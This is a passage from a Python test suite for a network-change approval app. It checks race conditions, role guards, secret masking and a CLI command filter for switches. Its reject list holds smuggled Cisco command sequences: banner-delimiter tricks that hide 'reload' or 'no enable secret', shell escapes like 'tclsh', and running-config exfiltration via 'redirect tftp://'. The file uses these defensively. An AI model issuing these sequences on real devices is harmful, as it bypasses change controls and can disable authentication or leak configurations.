        return {"device_id": device_id, "hostname": "sw1", "ip": "", "status": "success", "output": "ok", "duration_ms": 1}

    monkeypatch.setattr("app.api.approvals._execute_on_single_device", fake_execute)
    actions = [
        lambda: client.post(f"/api/approvals/{rid}/approve", headers=a, json={}),
        lambda: client.post(f"/api/approvals/{rid}/reject", headers=a, json={}),
        lambda: client.post(f"/api/approvals/{rid}/cancel", headers=n),
        lambda: client.post(f"/api/approvals/{rid}/reject", headers=a, json={}),
        lambda: client.post(f"/api/approvals/{rid}/cancel", headers=a),
    ]
    results = _race(len(actions), lambda i: actions[i]())
    codes = [r.status_code for r in results]
    assert codes.count(200) == 1, codes
    assert all(c in (400, 409) for c in codes if c != 200), codes
    final = next(i for i in client.get("/api/approvals", headers=a).json()["items"] if i["id"] == rid)
    assert final["status"] in ("executed", "rejected", "cancelled")
    assert len(calls) == (1 if final["status"] == "executed" else 0)


def test_approve_failure_after_claim_never_stays_executing(client, monkeypatch):
    n = _login(client, "neteng", "NetEng123!")
    a = _login(client, "admin", "Admin123!")
    dev = _first_device_id(client, a)
    rid = _pending_request(client, n, "Fails after claim", dev)

    def boom(*args, **kwargs):
        raise RuntimeError("simulated failure after claim")

    monkeypatch.setattr("app.api.approvals.get_client_ip", boom)
    with pytest.raises(RuntimeError):
        client.post(f"/api/approvals/{rid}/approve", headers=a, json={})
    monkeypatch.undo()
    with SessionLocal() as db:
        row = db.get(ChangeRequest, rid)
        assert row.status == "failed"
        assert "simulated failure" in (row.execution_result_json or "")


def test_fail_stale_executing_marks_only_old_rows(client):
    n = _login(client, "neteng", "NetEng123!")
    a = _login(client, "admin", "Admin123!")
    dev = _first_device_id(client, a)
    old_id = _pending_request(client, n, "Stale executing", dev)
    fresh_id = _pending_request(client, n, "Fresh executing", dev)
    now = datetime.now(timezone.utc)
    with SessionLocal() as db:
        for rid, age in ((old_id, 90), (fresh_id, 1)):
            db.execute(
                update(ChangeRequest)
                .where(ChangeRequest.id == rid)
                .values(status="executing", reviewed_at=now - timedelta(minutes=age))
            )
        db.commit()
        assert fail_stale_executing(db, older_than_minutes=30) >= 1
        assert db.get(ChangeRequest, old_id).status == "failed"
        assert db.get(ChangeRequest, fresh_id).status == "executing"
        db.execute(update(ChangeRequest).where(ChangeRequest.id == fresh_id).values(status="cancelled"))
        db.commit()


def test_helpdesk_guard_covers_default_and_no_interface(client):
    h = _login(client, "helpdesk", "Helpdesk123!")
    dev = _first_device_id(client, h)
    for first in [
        "default interface GigabitEthernet1/0/21",
        "def int GigabitEthernet1/0/21",
        "no interface GigabitEthernet1/0/21",
        "no int Gi1/0/21",
        "default interface range GigabitEthernet1/0/21 - 22",
        "no interface range GigabitEthernet1/0/21 - 22",
    ]:
        r = client.post(
            "/api/approvals",
            headers=h,
            json={"title": "Guard bypass", "device_ids": [dev], "commands": [first], "save_config": False},
        )
        assert r.status_code == 403, (first, r.status_code, r.text)


def test_approval_caps(client):
    n = _login(client, "neteng", "NetEng123!")
    dev = _first_device_id(client, n)
    too_many = client.post(
        "/api/approvals",
        headers=n,
        json={"title": "Too many", "device_ids": [dev], "commands": [f"description x{i}" for i in range(201)]},
    )
    assert too_many.status_code == 422
    too_long = client.post(
        "/api/approvals",
        headers=n,
        json={"title": "Too long", "device_ids": [dev], "commands": ["description " + "a" * 600]},
    )
    assert too_long.status_code == 422
    many_dev = client.post(
        "/api/approvals",
        headers=n,
        json={"title": "Many devs", "device_ids": list(range(1, 202)), "commands": ["logging buffered 16384"]},
    )
    assert many_dev.status_code == 422


def test_auditor_sees_masked_approvals(client):
    n = _login(client, "neteng", "NetEng123!")
    r = _login(client, "auditor", "Auditor123!")
    dev = _first_device_id(client, n)
    created = client.post(
        "/api/approvals",
        headers=n,
        json={
            "title": "Mask test",
            "device_ids": [dev],
            "commands": ["snmp-server community SuperSecretComm RW"],
            "save_config": False,
        },
    )
    assert created.status_code == 201, created.text
    listing = client.get("/api/approvals", headers=r)
    assert listing.status_code == 200
    mine = [i for i in listing.json()["items"] if i["id"] == created.json()["id"]]
    assert mine and "SuperSecretComm" not in mine[0]["commands_text"]
    client.post(f"/api/approvals/{created.json()['id']}/cancel", headers=n)


def test_protect_port_resolves_canonical_name(client):
    a = _login(client, "admin", "Admin123!")
    dev = _first_device_id(client, a)
    missing = client.put(
        f"/api/devices/{dev}/ports/Gi9/9/9/protect",
        headers=a,
        json={"is_protected": True, "reason": "x"},
    )
    assert missing.status_code == 404
    ports = client.get(f"/api/devices/{dev}/ports", headers=a).json()["ports"]
    target = next(p for p in ports if not p["is_protected"] and p["mode"] == "access")
    on = client.put(
        f"/api/devices/{dev}/ports/{target['short_name']}/protect",
        headers=a,
        json={"is_protected": True, "reason": "canonical test"},
    )
    assert on.status_code == 200, on.text
    assert on.json()["port_name"] == target["name"]
    off = client.put(
        f"/api/devices/{dev}/ports/{target['name']}/protect",
        headers=a,
        json={"is_protected": False, "reason": "x"},
    )
    assert off.status_code == 200
    ports2 = client.get(f"/api/devices/{dev}/ports?refresh=true", headers=a).json()["ports"]
    assert not next(p for p in ports2 if p["name"] == target["name"])["is_protected"]


@pytest.mark.parametrize("cmd", ["show tech-support", "show tech", "show tech-support | include password"])
def test_show_tech_support_needs_unmask(cmd):
    from app.services.cli_policy import evaluate_cli_command

    assert evaluate_cli_command(cmd, "read", can_unmask=False)[0] is False
    assert evaluate_cli_command(cmd, "read", can_unmask=True)[0] is True


ROUND4_ACCEPT = [
    ["banner motd ^", "WARNING", "Do not attempt unauthorized access", "Clear your session > SIEM", "end", "^"],
    ["flow exporter FE1", "destination 10.1.1.5", "source Vlan10", "exit"],
    ["monitor session 1 type erspan-source", "source interface Gi1/0/1"],
    ["policy-map QOS", "class VOICE", "priority percent 10", "exit", "exit"],
    ["key chain OSPF", "key 1", "key-string abc123", "exit", "exit"],
    ["interface Gi1/0/5", "description x", "exit", "interface Gi1/0/6", "shutdown"],
    ["do show run | include (Gi|Te)"],
    ["do show log | include (error|redundant)"],
    ["banner login ^", "Authorized use only", "^"],
    ["banner motd ^C *** CORP ***", "Do not attempt unauthorized access. ^C"],  # bulk template shape
    ["interface Vlan10", "ip address 10.0.10.1 255.255.255.0", "exit"],
    ["flow exporter FE1", "source Loopback0", "exit"],
    ["system jumbomtu 9216"],
]
ROUND4_REJECT = [
    ["banner motd ^", "reload"],  # unterminated banner
    ["banner motd ^Unauthorized^", "reload"],
    ["banner motd ^", "x", "^", "reload"],
    ["banner # hello #", "do reload", "h"],  # typeless banner closes on line one
    ["banner # hello #", "do show run | redirect tftp://x", "h"],
    ["banner foo ^", "reload", "^"],
    ["banner ^", "reload", "^"],
    ["banner config-save #", "c", "no aaa new-model", "snmp-server contact #"],
    ["banner c #", "c", "event manager applet x", "snmp-server contact #"],
    ["banner s #", "s", "no enable secret", "banner motd #x#"],
    ["banner p #", "p", "tclsh", "#"],
    ["banner m ^", "reload", "^"],
    ["ban motd ^", "reload", "^"],
    ["banner motd x", "reload", "x"],  # alphanumeric delimiter
    ["banner motd %", "reload", "%"],
    ["banner motd #", "hello", "# no aaa new-model"],  # text after the closing delimiter
    ["banner motd #"] + ["line"] * 41 + ["#"],
    ["banner motd #", "x" * 201, "#"],
    ["source background x.py"],
    ["source x"],
    ["source cleanup"],
    ["source scripts/x"],
    ["source bootflash"],
    ["source interface x.py"],
    ["source vlan bootflash:x"],
    ["sour x.py"],
    ["sourc bootflash:x.py"],
    ["do sh run | i x|re tftp://192.0.2.1/f"],
    ["do sh run | i x|t flash:x"],
    ["do sh run | i x|redirect"],
    ["do sh run | i x|vsh"],
    ["do sh run | i x|sscp h f"],
    ["tclsh"],
    ["app-hosting install appid x package tftp://192.0.2.1/f"],
    ["system switchover"],
    ["squeeze flash:"],
    ["source bootflash:x.tcl"],
    ["source script.tcl"],
    ["source"],
    ["interface Gi1/0/1", "interface Gi1/0/2", "exit", "exit", "more system:running-config"],
    ["ip route 0 0 1.1.1.1"],
    ["bash"],
    ["vsh"],
    ["feature bash-shell"],
    ["do sh run | i x|redirect x"],
    ["do sh run | i x|tee flash:y"],
]


@pytest.mark.parametrize("body", ROUND4_ACCEPT)
def test_round4_config_bodies_accepted(body):
    from app.services.cli_policy import evaluate_config_commands

    assert evaluate_config_commands(body) is None


@pytest.mark.parametrize("body", ROUND4_REJECT)
def test_round4_config_bodies_rejected(body):
    from app.services.cli_policy import evaluate_config_commands

    assert evaluate_config_commands(body) is not None
